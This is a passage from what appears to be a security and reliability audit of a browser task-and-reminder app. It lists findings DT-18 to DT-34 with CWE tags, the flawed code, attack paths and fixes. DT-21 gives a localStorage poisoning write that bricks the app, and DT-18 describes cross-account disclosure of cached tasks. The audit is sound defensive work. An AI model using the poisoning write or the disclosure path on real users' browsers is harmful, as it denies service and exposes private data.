    if(!s.metadata.fromCache){LSset('dt.cache',fresh);if(mode==='loading'){clearTimeout(timer);mode='db';status='Saved to your account';loaded()}}
```

**Description.** The app resolves the signed-in identity at L224 and scopes its *remote* store to it at L225 (`col=db.collection('data/users/'+uid)`). It does not scope its *local* store at all. Every non-cache snapshot writes the complete normalised corpus to the constant key `dt.cache` — `norm()` keeps `title` and `details` verbatim via `String()`, so every task title and every free-text details body is stored in plaintext. Nothing ever removes it: the only `removeItem` in the file is L315, whose filter is `k.startsWith('dt.fired.')`. boot() then reads it at L220 and renders it at L221, *before* `await Promise.all([use('db'),use('user')])` on L223 has resolved any identity. On the next load in the same browser profile, the previous account's tasks are painted on screen regardless of who is now signed in.

**Attack path.** User A signs in and uses the app, then the session changes. The app has no sign-out of its own — identity comes from `window.claude.use('user')` — so the realistic trigger is an account switch at the host level or a second person using the same browser profile. User B opens the app; L220-221 paint A's corpus before L224 resolves who B is.

**Impact.** Cross-account disclosure of one user's private day plan — meeting names, colleagues' names, health items — to a different person on a shared device, and to any same-origin script. The content is low-sensitivity, but this is a confidentiality boundary the app has already drawn correctly for the remote store and simply failed to draw for the local one.

**Remediation.** Key the cache by uid, do not paint before identity is known, and sweep foreign cache keys on every identity resolution.

```js
const cacheKey=uid=>'dt.cache.'+uid;

// boot(): resolve identity first, then hydrate
const uid=user&&user.id?await user.id().catch(()=>null):null;
if(uid){
  try{Object.keys(localStorage)
    .filter(k=>k.startsWith('dt.cache.')&&k!==cacheKey(uid))
    .forEach(k=>localStorage.removeItem(k))}catch(e){}
  const c=LS(cacheKey(uid));
  if(Array.isArray(c)){tasks=c.map(x=>norm(x.id,x));render()}
}
// snapshot handler
if(!s.metadata.fromCache&&uid)LSset(cacheKey(uid),fresh);
```

`dt.tasks` (L214-215, L234) is equally unscoped. There is no identity in local mode today, so it is not a cross-account leak now, but it must come under the same rule the moment auth exists.

**Rewrite note.** Supabase stores its session in localStorage and React Query persisters commonly do the same, so this exact mistake is one default away. Namespace every persisted cache by `session.user.id`, subscribe to `supabase.auth.onAuthStateChange` and call the persister's `removeClient()` on `SIGNED_OUT` and on any user-id change, and do not hydrate cached rows until `getSession()` has resolved. Given that RLS already protects the server side, prefer not persisting task bodies to the browser at all unless the offline story genuinely requires it — a `persistQueryClient` whitelist that excludes the task-body queries is the smallest safe default.

**Merged from** (3 raw reports): `storage: dt.cache holds the full plaintext task corpus, is not keyed by user, and is rendered before authentication`; `authz: Account-scoped task data cached to an unscoped, never-cleared localStorage key`; `privacy: localStorage cache key dt.cache is not scoped to the signed-in account`.

---

#### DT-20 — `onSnapshot` error handler discards the error, so an authorization failure is indistinguishable from a network drop

| | |
|---|---|
| **Severity** | Medium |
| **Category** | authz |
| **CWE** | CWE-390: Detection of Error Condition Without Action |
| **Location** | `src/index.html:232` |
| **Status** | CONFIRMED |
| **Rewrite class** | CARRIES |

```js
  },()=>{clearTimeout(timer);if(mode==='loading')goLocal('Couldn’t reach your saved tasks, so changes stay in this browser');else{mode='offline';status='Lost the connection to your saved tasks. Reopen the app to edit.';render()}});
```

**Description.** The error callback at L232 takes no parameter at all, so the error object — and with it any code such as `permission-denied` — is unreachable. The handler branches purely on `mode`. In the `loading` branch it calls `goLocal()` (L234), which sets `mode='local'`; `canEdit()` (L193) then returns true and every subsequent write takes the `else LSset('dt.tasks',tasks)` arm of `persist()`/`unpersist()` (L214-215). The message it passes is a pure connectivity story. So an expired session, a revoked grant or a rules change presents to the user as a transient network issue, and the app's response to a permission denial is to re-enable writes against a browser-wide key. The same discard pattern appears at L217 (`window.claude.use(n).catch(()=>null)`) and L224 (`user.id().catch(()=>null)`), so an authorization failure during boot is equally invisible.

**Attack path.** No attacker required; triggered by session expiry, a revoked grant or a rules change.

**Impact.** A security-relevant failure is reported as a network blip, the user is never told their session is no longer valid, and account content is written to an unscoped local key as the remedy.

**Correction.** Worth stating explicitly: `goLocal()` also replaces `tasks` with the contents of `dt.tasks` (empty, in the common account case) at the same moment the user is told it is a network problem, so the visible effect is the day emptying out — see DT-09. The "unscoped local key" consequence depends on DT-18 being real, so read this as a compounding factor rather than an independent data-exposure finding.

**Remediation.** Accept the parameter and branch on it. Apply the same at L217 and L224 instead of swallowing with `catch(()=>null)`.

```js
},err=>{
  clearTimeout(timer);
  const code=err&&(err.code||err.status);
  if(code==='permission-denied'||code===401||code===403){
    mode='denied';tasks=[];
    status='Your session is no longer valid — sign in again to see your tasks.';
    render();return;                       // canEdit() stays false; no local writes
  }
  if(mode==='loading')goLocal('Couldn’t reach your saved tasks, so changes stay in this browser');
  else{mode='offline';status='Lost the connection to your saved tasks. Reopen the app to edit.';render()}
});
```

**Rewrite note.** PostgREST and Supabase Realtime return distinguishable failures — 401/403 and `PGRST301` / JWT-expired versus a socket error — and conflating them is just as easy to write in the new stack. Handle them separately in a single shared error mapper: on an auth failure call `supabase.auth.refreshSession()` once and, if that fails, `signOut()` and clear the persisted query cache; never fall back to a writable local store. Log the error code to the server (or Sentry) — the current handler throws away the single most useful piece of diagnostic information, and the Next.js build should not repeat that.

---

---

#### DT-21 — Unvalidated JSON from `localStorage` is consumed without a type check, and one throw at top level kills every handler, `boot()` and the reminder timer

| | |
|---|---|
| **Severity** | Medium |
| **Category** | availability |
| **CWE** | CWE-20: Improper Input Validation |
| **Location** | `src/index.html:312` |
| **Status** | CONFIRMED |
| **Rewrite class** | CARRIES |

```js
let firedDay=ymd(new Date()),fired=new Set(LS('dt.fired.'+firedDay)||[]),snoozes=[],lastMin=-1;
```

**Description.** `LS()` at L169 guards only against a parse error — `catch(e){return null}` — and never inspects the type of what it parsed. Three consumers then dereference the result unguarded. The worst is L312, a bare top-level statement inside the single `{ … }` block that spans L162–L429: it feeds the parsed value straight into `new Set(...)`, and `||[]` rescues only falsy values, so any truthy non-iterable (`5`, `true`, `{}`) throws a `TypeError`. There is no `try`/`catch` around the block and no `window.onerror` or `unhandledrejection` anywhere in the file, so L313–L428 never evaluate: no event handlers are bound (L390–L393, L426), `setInterval(tick,15000)` at L427 never starts, and `boot()` at L428 is never called. The page sits on the static placeholder from L139, `Loading your tasks…`, and it reproduces on every reload. Two weaker variants exist inside `boot()`: L220 checks `Array.isArray(c)` but not the elements, so a `null` element makes `norm(x.id,x)` throw on `x.id`; and L234 calls `.map` on `(LS('dt.tasks')||[])`, which throws for a truthy non-array. The app offers no way to clear its own storage.

**Attack path.** Any same-origin script — a co-resident artifact on the Claude Artifacts origin, or a browser extension content script — writes `localStorage['dt.fired.<today>'] = '{}'`. The same state is reachable without an attacker from a quota-truncated or otherwise corrupted write.

**Impact.** Reload-surviving denial of service of the whole application, with no error message and no in-app recovery; the user has to open DevTools or clear site data.

**Correction.** "Permanent" needs bounding. The key is day-scoped, so a poisoned `dt.fired.<today>` self-heals at local midnight when L312 reads an absent `dt.fired.<tomorrow>` — it bricks the app for the rest of that day and is trivially re-armed. Note also that the day-rollover cleanup at L315, which would otherwise purge stale `dt.fired.*` keys, never runs. The three cases are not equally severe: only L312 is pre-handler. L220 and L234 throw inside the async `boot()`, so handlers are already bound and the failure surfaces as a live but permanently "Loading your tasks…" UI rather than a dead page.

**Remediation.** Give `LS()` an expected shape, validate elements before `norm()`, quarantine the offending key rather than merely surviving it, and move the L312 initialisation out of module scope so no persisted value can throw before handlers bind.

```js
const LS=(k,ok)=>{try{const v=JSON.parse(localStorage.getItem(k));return (ok&&!ok(v))?null:v}catch(e){return null}};

// module scope: no persisted read here
let firedDay='',fired=new Set(),snoozes=[],lastMin=-1;

// called from boot() and from the day-rollover branch of tick()
function loadFired(day){
  const key='dt.fired.'+day,arr=LS(key,Array.isArray);
  if(arr===null&&localStorage.getItem(key)!==null){try{localStorage.removeItem(key)}catch(e){}}
  firedDay=day;fired=new Set((arr||[]).filter(x=>typeof x==='string'));
}

// L220
const c=LS('dt.cache',Array.isArray);
if(c)tasks=c.filter(x=>x&&typeof x==='object').map(x=>norm(x.id,x));
// L234
tasks=(LS('dt.tasks',Array.isArray)||[]).filter(x=>x&&typeof x==='object').map(x=>norm(x.id,x));
```

**Rewrite note.** Any client persistence layer reintroduces this — a module-scope throw in a Next.js client component is equally fatal and equally invisible. Parse every persisted blob through a Zod schema with `.catch(fallback)` so a malformed value degrades to the default instead of throwing, stamp the persisted shape with a version and drop it on mismatch, and wrap the app root in a React error boundary whose fallback offers "clear local data and reload". Keep reminder bookkeeping (`fired`, snoozes) in Postgres rather than in a localStorage blob read at module-evaluation time.

**Merged from** (4 raw reports): unvalidated `dt.fired.<date>` read at module top level bricks the app; non-iterable JSON in `dt.fired.<date>` makes `new Set()` throw at top level; `dt.cache` and `dt.tasks` deserialised without element-level or size validation, aborting `boot()`; `dt.cache` array type-checked but its elements are not.

---

#### DT-24 — The 3-toast cap destroys reminders that are already marked fired, and evicts save-failure notices

| | |
|---|---|
| **Severity** | Medium |
| **Category** | availability |
| **CWE** | CWE-390: Detection of Error Condition Without Action |
| **Location** | `src/index.html:337` |
| **Status** | CONFIRMED |
| **Rewrite class** | CARRIES |

```js
  box.prepend(el);while(box.children.length>3)box.lastChild.remove();
```

**Description.** One prune loop causes two distinct failures. First, `tick()` commits the suppression record before delivery: L320 is `if(nm>=at&&nm-at<=15&&!fired.has(k)){fired.add(k);LSset('dt.fired.'+today,[...fired]);notify(t)}`, so the key is persisted whether or not the toast survives. `popup()` prepends the newest toast and trims from the bottom, and the whole `for(const t of dayTasks(today))` loop at L317 is synchronous, so when four or more reminders come due in the same tick the earliest ones are detached before any paint and before the `aria-live="assertive"` region on `#toasts` (L159) is processed — not seen, not announced, and already in `fired`, so they never return that day. Second, `flash()` at L339 does `$('#toasts').append(el)`, which places error messages at exactly the node `lastChild` points to. A reminder burst therefore deletes the save-failure notices produced by `chain()`'s `catch(e=>flash(failMsg(e)))` at L213 — the app's only channel for reporting that a write did not land.

**Impact.** Reminders are dropped precisely in the situation the feature exists for: a batch of overdue items discovered when the user returns to the app. And the one mechanism for reporting failed saves can be destroyed by the same event that makes saves likely to fail.

**Remediation.** Mark a reminder delivered only after it is actually shown, coalesce overflow instead of discarding it, and move status/error messages into their own region with its own politeness setting.

```html
<div id="toasts" aria-live="assertive"></div>
<div id="notices" role="status" aria-live="polite"></div>
```

```js
// popup() reports whether the toast survived the cap
function popup(t,kind){
  const box=$('#toasts'),el=document.createElement('div');
  /* … build el … */
  box.prepend(el);
  const extra=[...box.children].slice(3);
  if(extra.length){extra.forEach(n=>n.remove());digest(extra.length)}  // "N more reminders due"
  return el.isConnected;
}
// tick(): commit only on confirmed delivery
if(nm>=at&&nm-at<=15&&!fired.has(k)){
  if(notify(t)){fired.add(k);LSset('dt.fired.'+today,[...fired])}
}
// flash() targets #notices, which the reminder cap never touches
function flash(msg){/* … */ $('#notices').append(el)}
```

Because `flash()` already self-removes after 3800 ms (L339), moving it out of the pruned stack needs a persistence decision too: a failed write deserves a sticky indicator, not a timer.

**Rewrite note.** Both halves port directly. Write `delivered_at` on a `reminder_deliveries` row only after delivery is confirmed — the push `showNotification` promise resolving, or the in-page item rendering — and keep undelivered rows in a queue the user can open. Render two separate toast regions as distinct React portals (`aria-live="assertive"` for reminders, `role="status"` for notices), so a reminder burst cannot evict a mutation error, and so error notices do not inherit assertive politeness and interrupt reminders. Mutation errors should set persistent per-row state, not a transient toast.

**Merged from** (2 raw reports): the 3-toast cap counts `flash()` error toasts, so a reminder burst silently deletes save-failure notices; when more than three reminders come due in the same tick the extras are deleted from the DOM before the user can see them and are already marked fired.

---

#### DT-25 — The boot timeout only changes the status text, so an unresponsive host capability leaves the app permanently read-only with reminders disabled

| | |
|---|---|
| **Severity** | Medium |
| **Category** | availability |
| **CWE** | CWE-1088: Synchronous Access of Remote Resource without Timeout |
| **Location** | `src/index.html:222` |
| **Status** | CONFIRMED |
| **Rewrite class** | CARRIES |

```js
  const timer=setTimeout(()=>{if(mode==='loading'){status='Still reaching your saved tasks…';render()}},10000);
```

**Description.** `boot()` awaits three host-controlled promises with no deadline on any of them: `Promise.all([use('db'),use('user')])` at L223, `user.id()` at L224, and the first `onSnapshot` callback registered at L227. `use()` at L217 attaches `.catch(()=>null)`, which converts a rejection into `null` but does nothing about a promise that never settles. The timer at L222 assigns `status` and calls `render()`; it never assigns `mode` and never calls `goLocal()`. So `mode` stays `'loading'` indefinitely, `canEdit()` at L193 stays false, and every mutator bails with "Still loading your tasks…" (L238, L244, L248). `tick()` returns at its first line, L316 `if(mode==='loading')return;`, so no reminder is ever evaluated.

**Impact.** Both core functions — editing and reminders — are lost for the whole session, behind a plausible-looking "still loading" message with no recovery path.

**Correction.** Two refinements. The timer is cleared on every exit path that does change `mode` (L226, L230, L232), so the only way it fires is a genuine stall — the finding is right about that. And the UI is not entirely dead: the cached list rendered at L220–L221 is present and navigable, so this is loss of editing and reminders, not loss of the whole view.

**Remediation.** Make the timeout actually fall back, and race each awaited host promise against its own deadline.

```js
const deadline=(p,ms)=>Promise.race([p,new Promise((_,rej)=>setTimeout(()=>rej(new Error('timeout')),ms))]);

const timer=setTimeout(()=>{
  if(mode==='loading')goLocal('Couldn’t reach your saved tasks in time — changes stay in this browser');
},10000);

const [db,user]=await deadline(Promise.all([use('db'),use('user')]),8000).catch(()=>[null,null]);
const uid=user&&user.id?await deadline(user.id(),8000).catch(()=>null):null;
```

Sequence this behind the DT-09 fix: `goLocal()` at L234 replaces `tasks` with `LS('dt.tasks')`, so firing it from the timeout while an account cache is on screen would blank the list — trading a hang for data appearing to vanish.

**Rewrite note.** The same hang sits behind any remote fetch. Give every Supabase call an explicit `AbortSignal.timeout(...)`, pair React Query `retry` settings with an error state that renders an actionable fallback, and never leave a loading state that gates writes without a deadline. Reminder delivery in particular must not depend on the data fetch completing — once scheduling moves server-side (DT-36), the client's loading state is irrelevant to whether a reminder arrives.

---

#### DT-26 — `LS()` maps corrupt JSON to `null`, so a damaged local store is indistinguishable from a first run and the next save overwrites it

| | |
|---|---|
| **Severity** | Medium |
| **Category** | correctness |
| **CWE** | CWE-390: Detection of Error Condition Without Action |
| **Location** | `src/index.html:169` |
| **Status** | CONFIRMED |
| **Rewrite class** | CARRIES |

```js
const LS=k=>{try{return JSON.parse(localStorage.getItem(k))}catch(e){return null}};
```

**Description.** `LS()` returns `null` for both "key absent" — `JSON.parse(null)` evaluates to `null` — and "key present but unparseable", so the two cases are indistinguishable to every caller. `goLocal()` at L234 does `tasks=(LS('dt.tasks')||[]).map(x=>norm(x.id,x))`, so a truncated or tampered `dt.tasks` yields an empty list that looks exactly like a fresh install. The app proceeds normally, and `persist()` in local mode (L214) is `LSset('dt.tasks',tasks)` — a whole-array overwrite with no read-modify-merge — so the very first edit destroys the damaged but possibly recoverable original. `startEmpty()` at L239 writes the same empty array. A truncated write is a realistic cause here, since `LSset` at L170 swallows quota failures entirely with `catch(e){}`.

**Impact.** Silent, irreversible loss of a local-mode user's entire task history, presented to them as an ordinary empty day.

**Correction.** The sample-day step is conditional and in the realistic case does not happen: `loaded()` at L235 is `if(!tasks.length&&!LS('dt.nosample')){preview=true;tasks=sample();sel=null}`, and any user who has ever kept the sample or started empty has `dt.nosample` set (L239/L240). A returning local-mode user with a corrupted store therefore sees a blank day, not the sample — if anything more convincingly "nothing was ever here". The core claim is unaffected.

**Remediation.** Report the parse failure through a sentinel rather than an exception — throwing from `LS()` would make L312 a module-scope throw and brick the page (DT-21) — preserve the raw string, and tell the user instead of overwriting.

```js
const LS=(k,out)=>{
  const s=localStorage.getItem(k);
  if(s===null)return null;
  try{return JSON.parse(s)}
  catch(e){
    if(out)out.corrupt=true;
    try{localStorage.setItem(k+'.corrupt.'+Date.now(),s)}catch(_){}
    return null;
  }
};

function goLocal(msg){
  mode='local';
  const st={},raw=LS('dt.tasks',st);
  if(st.corrupt){
    status='Your tasks saved in this browser were damaged and could not be read. A copy has been kept.';
    tasks=[];blockWrites=true;render();return;
  }
  status=msg;tasks=(raw||[]).map(x=>norm(x.id,x));loaded();render();
}
```

The backup write only helps if the quota failure that may have caused the corruption is itself handled (DT-06); otherwise `setItem` silently no-ops and the copy is never made.

**Rewrite note.** Any client-side persistence has the same ambiguity. Validate cached state against a Zod schema and, on a parse or validation failure, move the raw value aside under `<key>.corrupt.<timestamp>`, surface a recoverable error, and refuse writes to that key until the user acknowledges it. With Supabase as the source of truth the blast radius shrinks to the offline cache, which is the right place for it — but the offline mutation queue must never be flushed over a store it could not read.

---

#### DT-27 — Snoozing a reminder destroys it: snoozes live in memory while the fired ledger is persisted

| | |
|---|---|
| **Severity** | Medium |
| **Category** | correctness |
| **CWE** | CWE-672: Operation on a Resource after Expiration or Release |
| **Location** | `src/index.html:312` |
| **Status** | CONFIRMED |
| **Rewrite class** | CARRIES |

```js
let firedDay=ymd(new Date()),fired=new Set(LS('dt.fired.'+firedDay)||[]),snoozes=[],lastMin=-1;
```

**Description.** The two halves of the reminder state have opposite lifetimes and are declared on the same line. `fired` is rehydrated from `dt.fired.<today>` on load and written on every fire (L320). `snoozes` is initialised to `[]` and never persisted anywhere — `grep -n snoozes` returns only L312, the drain at L322, and the push at L335, `snoozes.push({id:t.id,at:Date.now()+600000})`. The fired key is `${t.id}|${t.time}|${t.remind}` (L319) and is committed the instant the original reminder fires, so after a reload inside the ten-minute snooze window `fired.has(k)` is true and the original is suppressed for the rest of the day, while the deferral meant to replace it no longer exists. The net result of pressing Snooze and then reloading, closing the tab or crashing is no reminder at all.

**Impact.** The snooze button quietly destroys the reminder it was meant to defer — worse than having no snooze at all, because the user believes the reminder is still coming.

**Correction.** The original finding also claimed that N clicks queue N notifications because `snoozes` has no dedup. That does not hold: the toast click handler at L333–L336 ends with `el.remove()` on any `data-a` action, so the toast is detached after the first click and a second snooze click on the same notification is impossible. Multiple entries for one task require sequential fire → snooze → fire → snooze cycles, which is the intended behaviour.

**Remediation.** Persist snoozes with the same key and lifecycle as `fired`, and re-arm them on load.

```js
const snoozeKey=d=>'dt.snooze.'+d;
let snoozes=[]; // populated in boot(), alongside loadFired()

function loadSnoozes(day){
  snoozes=(LS(snoozeKey(day),Array.isArray)||[])
    .filter(s=>s&&typeof s.id==='string'&&Number.isFinite(s.at));
}
// L335
if(a==='snooze'){
  snoozes=snoozes.filter(s=>s.id!==t.id).concat({id:t.id,at:Date.now()+600000});
  LSset(snoozeKey(firedDay),snoozes);
}
// L322 — the existing predicate is already right for catch-up: an `at` that
// elapsed while the tab was closed satisfies s.at<=Date.now() and fires late.
const due=snoozes.filter(s=>s.at<=Date.now());
snoozes=snoozes.filter(s=>s.at>Date.now());
if(due.length)LSset(snoozeKey(firedDay),snoozes);
```

The day-rollover branch at L315 must clear stale `dt.snooze.*` keys the same way it clears `dt.fired.*`.

**Rewrite note.** A snooze is a scheduling decision and belongs with the schedule, not in component state: store it as `snoozed_until timestamptz` on the occurrence row, or as `reminder_deferrals(task_id, occurrence_day, snoozed_until)` under the same RLS policy as `tasks`. With server-side delivery (DT-36) the deferral survives reloads, device switches and the tab being closed, which is the entire point of a snooze. The scheduler must fire a deferral whose `snoozed_until` has already passed when it next runs, rather than skipping it as stale.

---

#### DT-30 — Optimistic UI with no reconciliation: "Saved." is reported for edits to tasks that no longer exist and for writes that are later rejected

| | |
|---|---|
| **Severity** | Medium |
| **Category** | correctness |
| **CWE** | CWE-393: Return of Wrong Status Code |
| **Location** | `src/index.html:256` |
| **Status** | CONFIRMED |
| **Rewrite class** | CARRIES |

```js
  editing=null;render();tick();flash(v.time&&v.remind>=0?`Saved. Reminder set for ${fmtT(v.time)}${v.remind?`, ${REM[v.remind].replace(' before','')} before`:''}.`:'Saved.')}
```

The guard it sits outside of, two lines above at L254:

```js
  else{const t=tasks.find(x=>x.id===editing.id);if(t){Object.assign(t,v);persist(t)}sel=editing.id}
```

**Description.** Two instances of the same defect. The `if(t)` guard at L254 correctly skips both the assignment and the write when the task has vanished from `tasks` — which happens whenever the snapshot handler replaces the array at L229 (`tasks=fresh`), including while the edit form is open — but the success toast at L256 sits outside the guard and fires unconditionally, complete with a specific reminder confirmation, having written nothing. Separately, every mutator applies its change in memory and renders before the write is attempted (toggle at L238–L239, save at L253–L254, delete at L257), and `chain()` at L213 is `qs[id]=(qs[id]||Promise.resolve()).then(fn).catch(e=>flash(failMsg(e)))` — the catch only flashes. It does not revert the already-mutated in-memory object, does not re-render, does not mark the task unsynced and does not retry; worse, the queued promise resolves after the catch, so the next write on that id proceeds as though nothing had failed. Once the 3.8-second toast expires — and it can be pruned early by DT-24 — the list, the dock badge and the tray menu all display state that was never stored.

**Impact.** Persistent divergence between what the app shows and what is stored, with an affirmative success message in both cases. On a multi-device setup this is how edits get silently lost.

**Remediation.** Move the toast inside the guard, handle the vanished-task case explicitly, and give `chain()` a rollback hook.

```js
const chain=(id,fn,onFail)=>{
  qs[id]=(qs[id]||Promise.resolve()).then(fn).catch(e=>{flash(failMsg(e));if(onFail)onFail(e)});
};
function persist(t,onFail){
  if(preview)return;
  if(mode==='db')chain(t.id,()=>col.doc(t.id).set(body(t)),onFail);
  else LSset('dt.tasks',tasks);
}
// L254
else{
  const t=tasks.find(x=>x.id===editing.id);
  if(!t){editing=null;render();return flash('That task was changed elsewhere and no longer exists.')}
  const prev={...t};
  Object.assign(t,v);
  persist(t,()=>{Object.assign(t,prev);t.unsynced=true;render()});
  sel=editing.id;
}
editing=null;render();tick();flash(/* success text */);
```

Render `unsynced` as a persistent per-row badge, not a toast — a transient message is exactly what DT-24 can delete before it is read.

**Rewrite note.** React Query's `onMutate` optimistic pattern reproduces this precisely unless `onError` rollback is written, and that step is optional and routinely skipped. Standardise every mutation on the full triple: `onMutate` snapshots the cache and applies the optimistic patch, `onError` restores the snapshot and sets row-level error state, `onSettled` invalidates the query. Derive the success message from the returned database row, not from the form values, and treat `update … returning *` with zero rows as "deleted elsewhere" rather than "saved" — under RLS a policy denial also returns zero rows, so distinguish the two before choosing the message.

**Merged from** (2 raw reports): editing a task that was removed elsewhere reports "Saved." while writing nothing; a rejected account write leaves the UI showing the unsaved state with no rollback and no re-render.

---

#### DT-31 — Normalize-on-read plus unconditional write-back makes every silent coercion in `norm()` a permanent rewrite of the stored record

| | |
|---|---|
| **Severity** | Medium |
| **Category** | data-integrity |
| **CWE** | CWE-704: Incorrect Type Conversion or Cast |
| **Location** | `src/index.html:228` |
| **Status** | CONFIRMED |
| **Rewrite class** | CARRIES |

```js
    const fresh=s.docs.map(d=>norm(d.id,d.data()||{}));
```

**Description.** `norm()` at L185 is the only validator in the file, and every one of its rejection branches is a silent substitution rather than an error: `title||'Untitled'`, `details||''`, `time` → `''` unless it matches `/^\d\d:\d\d$/`, `CATS[d.cat]?d.cat:'work'`, `REM[d.remind]!=null?+d.remind:-1`, `REP[d.repeat]?d.repeat:'once'`, `date` → today unless it matches `/^\d{4}-\d\d-\d\d$/`, `done` → `[]` unless it is an array, `+d.created||0`. L228 makes the normalised object the in-memory task. `persist()` at L214 then writes it back with `col.doc(t.id).set(body(t))`, and `body()` at L211 enumerates exactly nine fields — so `set()` replaces the document and any field the current build does not know about is deleted. The trigger is as innocuous as ticking a checkbox, since `toggle()` at L238–L239 calls `persist()` directly. A value written by a newer build, a field the schema gains later, or anything damaged in transit is silently and irreversibly replaced in the authoritative store.

**Impact.** Irreversible loss of real task data with no warning and no audit trail. A single unrecognised `repeat` value turns a recurring task into a one-off, permanently.

**Correction.** Two additions. `body()` at L211 also emits `done:t.done.slice(-60)`, so the same read-coerce-writeback loop destroys completion history beyond 60 entries on every save — the one field that is genuine history (see DT-34). And `CATS[d.cat]`, `REP[d.repeat]` and `REM[d.remind]` are bare object-literal lookups, so inherited keys such as `constructor` pass the guard and are stored verbatim, after which `+'constructor'` yields `NaN` for `remind` (see DT-39). The validator is not merely lossy; it is incorrect at the edges.

**Remediation.** Separate "coerce for display" from "write back". The cheap v1 change is to stop replacing the document and to carry unrecognised fields through.

```js
const KNOWN=new Set(['title','details','time','cat','remind','repeat','date','done','created']);

const norm=(id,d)=>{
  const extra={};
  for(const k of Object.keys(d))if(!KNOWN.has(k))extra[k]=d[k];
  return {id:String(id),_extra:extra,/* …existing coerced fields… */};
};

const body=t=>({...t._extra,title:t.title,details:t.details,time:t.time,cat:t.cat,
  remind:t.remind,repeat:t.repeat,date:t.date,done:t.done,created:t.created});
```

Where the host `db` exposes a merge or field-level update, prefer it to `set()`. Surface a coercion the user can see — a "this task had a setting this version doesn't recognise" badge — rather than performing it silently.

**Rewrite note.** The pattern survives any ORM. In Postgres let the column types and `CHECK` constraints be the validator, so a bad value is rejected at write time instead of silently rewritten at read time; update only the columns the user changed (`update tasks set title=$1 where id=$2`), never a full-row replace; and keep a `jsonb` escape hatch plus `updated_at` so a value this client version does not understand is preserved rather than erased. Note the ordering dependency: `CHECK` constraints turn today's silent coercion into a hard write rejection, so the visible error path (DT-06, DT-30) must land first or the failure mode just becomes a different silent one. Pair with DT-32.

---

#### DT-32 — Writes are whole-document `set()` with no schema version, transaction or merge, so concurrent devices overwrite each other and unknown fields are deleted

| | |
|---|---|
| **Severity** | Medium |
| **Category** | data-integrity |
| **CWE** | CWE-362: Concurrent Execution using Shared Resource with Improper Synchronization |
| **Location** | `src/index.html:214` |
| **Status** | CONFIRMED |
| **Rewrite class** | CARRIES |

```js
function persist(t){if(preview)return;if(mode==='db')chain(t.id,()=>col.doc(t.id).set(body(t)));else LSset('dt.tasks',tasks)}
```

**Description.** Every account write is an unconditional full-document `set(body(t))`. `col.doc` appears only at L214, L215 and L216, so there is no `update()`, no transaction, no merge option and no revision or `updatedAt` field compared before writing. `body()` at L211 enumerates a fixed nine-field shape with no `v` or `schema` marker, so any field outside that list is deleted on every write and nothing records which build wrote a stored record — there is no basis on which a future migration could ever run. `chain()` at L213 serialises writes per task id, but only within one tab; it gives no cross-device ordering. Two devices editing the same task inside the replication window silently overwrite each other, last-write-wins, including each other's `done` arrays.

**Impact.** Silent loss of completion marks and of any field a newer build wrote, with no rollback safety and no migration path.

**Correction.** Two refinements. The realtime `onSnapshot` listener registered at L227 keeps each tab's copy fresh, so the clobber window is replication latency plus local edit time rather than open-ended — which is why Medium, not High, is right for a single-user personal app. And `body()` truncates with `done:t.done.slice(-60)`, as does `toggle()` at L239, so completion history beyond 60 entries is destroyed on every write: a deterministic data loss, arguably more certain than the concurrency one.

**Remediation.** Stamp a schema version, stop replacing the whole document, and carry a revision for conflict detection.

```js
const SCHEMA=1;
const body=t=>({v:SCHEMA,rev:(t.rev||0)+1,updatedAt:Date.now(),
  title:t.title,details:t.details,time:t.time,cat:t.cat,remind:t.remind,
  repeat:t.repeat,date:t.date,done:t.done,created:t.created});

function persist(t){
  if(preview)return;
  if(mode!=='db')return LSset('dt.tasks',tasks);
  const next=body(t);t.rev=next.rev;
  chain(t.id,()=>col.doc(t.id).set(next,{merge:true}));
}
// onSnapshot (L228): refuse to normalise a document a newer build wrote
const fresh=s.docs.map(d=>{const raw=d.data()||{};return raw.v>SCHEMA?readOnly(d.id,raw):norm(d.id,raw)});
```

`{merge:true}` and the `rev` field are what the artifact `db` API can actually support; genuine compare-and-set needs a backend and is a rewrite-time fix, so v1 should at minimum notice a `rev` that moved underneath it and re-render rather than clobber.

**Rewrite note.** Postgres columns plus versioned SQL migrations solve the "unknown fields deleted" and "no schema version" halves outright — that part is obviated. Last-write-wins is not: add `updated_at timestamptz` maintained by a trigger and make updates conditional (`update tasks set … where id=$1 and updated_at=$2 returning *`), treating zero rows as a conflict the client must reconcile rather than retry blindly. Model completions as their own `task_completions` table (DT-34) so two devices completing different days cannot overwrite one another at all — the `done` array must not be ported as an array or `jsonb` column.

**Merged from** (2 raw reports): writes use whole-document `set()` with no version, transaction or merge; no schema version on stored documents, and `col.doc(t.id).set(body(t))` destroys any field a newer build wrote.

---

#### DT-34 — Completion history is truncated to the last 60 insertions, silently, irreversibly, and out of date order

| | |
|---|---|
| **Severity** | Medium |
| **Category** | data-integrity |
| **CWE** | CWE-212: Improper Removal of Sensitive Information Before Storage or Transfer |
| **Location** | `src/index.html:239` |
| **Status** | CONFIRMED |
| **Rewrite class** | CARRIES |

```js
  t.done=isDone(t,day)?t.done.filter(d=>d!==day):[...t.done,day].slice(-60);persist(t);render()}
```

**Description.** The cap is applied twice on the write path — L239 on toggle and L211 in `body()` on every serialisation — and never on the read path, since `norm()` at L185 does `done:Array.isArray(d.done)?d.done.filter(x=>typeof x==='string'):[]` with no cap and no sort. `slice(-60)` keeps the last 60 *insertions*, not the 60 most recent *dates*. `toggle(id,day=view)` at L238 appends `day` to the tail unconditionally, and `view` is freely moved by the prev/next/today handlers at L390–L392, so marking an old day complete appends an older date and evicts `done[0]` — the oldest insertion, which need not be the oldest date. `isDone()` at L187 is a plain `includes`, so an evicted date silently reads as not-done everywhere it is consulted (L264, L279, L281, L290). For `repeat:'daily'` 60 entries is about two months; for `weekdays`, about twelve weeks. Past that, every new completion evicts the oldest and past-day progress visibly changes its answer.

**Impact.** Permanent, unannounced loss of completion history for any long-running repeating task, written through to the authoritative store.

**Remediation.** If a cap is kept at all, sort by date and keep the most recent N — never insertion order — dedupe, and tell the user when trimming happens. ISO `yyyy-mm-dd` sorts lexicographically, so this is cheap.

```js
const DONE_CAP=400;
const trimDone=a=>{
  const s=[...new Set(a)].sort();
  if(s.length>DONE_CAP)flash('Older completion history for this task was trimmed.');
  return s.slice(-DONE_CAP);
};
// L239
t.done=isDone(t,day)?t.done.filter(d=>d!==day):trimDone([...t.done,day]);
// L211
const body=t=>({/* … */ done:trimDone(t.done) /* … */});
```

